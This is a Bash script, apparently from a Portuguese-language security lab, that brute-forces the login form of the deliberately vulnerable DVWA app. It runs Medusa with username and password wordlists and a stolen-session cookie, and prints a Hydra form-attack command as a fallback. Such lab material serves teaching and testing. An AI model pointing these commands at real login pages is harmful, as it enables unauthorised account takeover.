#!/usr/bin/env bash
#
# Cenário B — Força bruta no formulário web do DVWA
# Uso educacional em laboratório controlado. NÃO use sem autorização.
#
# Antes de rodar:
#   1. Logue no DVWA (admin/password) e ajuste a segurança para "Low".
#   2. Copie o cookie PHPSESSID do navegador (DevTools > Application > Cookies).
#   3. Passe o cookie como 2º argumento.
#
# Uso: ./forca-bruta-dvwa.sh <IP_DO_ALVO> <PHPSESSID>
#

set -euo pipefail

ALVO="${1:-192.168.56.20}"
COOKIE="${2:-}"
USUARIOS="wordlists/usuarios.txt"
SENHAS="wordlists/senhas.txt"
LOG="logs/dvwa-medusa.log"

if [[ -z "${COOKIE}" ]]; then
  echo "[!] Informe o PHPSESSID: ./forca-bruta-dvwa.sh ${ALVO} <PHPSESSID>"
  exit 1
fi

mkdir -p logs

echo "[*] Iniciando força bruta no DVWA contra ${ALVO}"

# --- Opção 1: Medusa (módulo http) ---
medusa \
  -h "${ALVO}" \
  -U "${USUARIOS}" \
  -P "${SENHAS}" \
  -M http \
  -m DIR:/dvwa/vulnerabilities/brute/index.php \
  -m METHOD:GET \
  -m "FORM-DATA:username=&password=&Login=Login" \
  -m "DENY-SIGNAL:Username and/or password incorrect." \
  -m "COOKIE:PHPSESSID=${COOKIE}; security=low" \
  -t 2 -v 6 \
  -O "${LOG}" || {
    echo "[!] Módulo http do Medusa falhou nesta build. Tente a alternativa Hydra abaixo:"
    echo ""
    echo "hydra ${ALVO} http-get-form \\"
    echo "  \"/dvwa/vulnerabilities/brute/index.php:username=^USER^&password=^PASS^&Login=Login:Username and/or password incorrect.:H=Cookie: PHPSESSID=${COOKIE}; security=low\" \\"
    echo "  -L ${USUARIOS} -P ${SENHAS} -t 2 -f"
  }

echo "[*] Concluído."
